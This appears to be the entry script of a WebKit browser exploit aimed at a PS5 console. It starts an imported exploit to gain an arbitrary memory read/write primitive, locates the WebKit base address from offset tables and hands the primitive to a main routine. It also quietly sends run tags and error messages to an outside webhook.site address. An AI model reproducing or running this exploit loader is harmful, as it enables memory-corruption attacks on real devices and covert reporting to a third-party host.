import { establishPrimitive } from "./webkit.js";
import { installWindowP } from "./utils/mem.js";

const output = document.getElementById("console");

const BC_URL = "https://webhook.site/4d327048-103e-4755-9d9b-08a81ca65f1e/b";
const RUN_ID = Math.floor(Math.random() * 0xfffff).toString(16);
let bcSeq = 0;
window.__bc = async (m) => {
  bcSeq++;
  const tag = RUN_ID + "-" + String(bcSeq).padStart(3, "0") + " " + m;
  try {
    await fetch(BC_URL + "?m=" + encodeURIComponent(tag), { mode: "no-cors", cache: "no-store" });
  } catch (e) {}
};

function writeLog(message, type = "log", replace = false) {
  let line = replace ? output.lastElementChild : null;
  if (!line) {
    line = document.createElement("div");
    output.appendChild(line);
  }
  let marker = "*";
  if (type === "error") marker = "-";
  if (type === "info" || type === "success") marker = "+";
  line.textContent = `[${marker}] ${message}`;
  output.scrollTop = output.scrollHeight;
}

function writeEvent(name, detail, type) {
  writeLog(detail == null || detail === "" ? name : `${name}: ${detail}`,
    type || (name === "Failed" ? "error" : "log"));
}

window.writeLog = writeLog;
window.jb = { mark: writeEvent };

async function getPrimitive() {
  writeLog("Starting WebKit exploit");
  const primitive = installWindowP(await establishPrimitive(writeEvent));
  if (!primitive || typeof primitive.read8 !== "function")
    throw new Error("Memory primitive unavailable");

  writeLog("ARW ready", "success");
  return primitive;
}

function getWebKitBase() {
  const ctor = globalThis.__ps5NativeCtor;
  if (typeof ctor !== "number" || typeof OFFSET_wk_host_constructor_candidates === "undefined")
    throw new Error("WebKit base inputs are unavailable");

  for (const offset of OFFSET_wk_host_constructor_candidates) {
    const base = ctor - offset;
    if (base >= 0x800000000 && base < 0x900000000 && base % 0x4000 === 0)
      return base;
  }

  throw new Error("WebKit base not found");
}

async function run() {
  const rejection = window.firmware.rejection();
  if (rejection)
    throw new Error(rejection);
  writeLog(`Agent: ${navigator.userAgent}`, "info");
  writeLog(`Firmware: ${window.fw_str}`, "info");
  const primitive = await getPrimitive();
  writeLog(`WebKit base: 0x${getWebKitBase().toString(16)}`, "info");

  await main(primitive);
}

window.__bc("boot");
run().catch(async (error) => {
  const msg = error instanceof Error ? error.message : String(error);
  await window.__bc("JSERR " + msg);
  writeLog(msg, "error");
});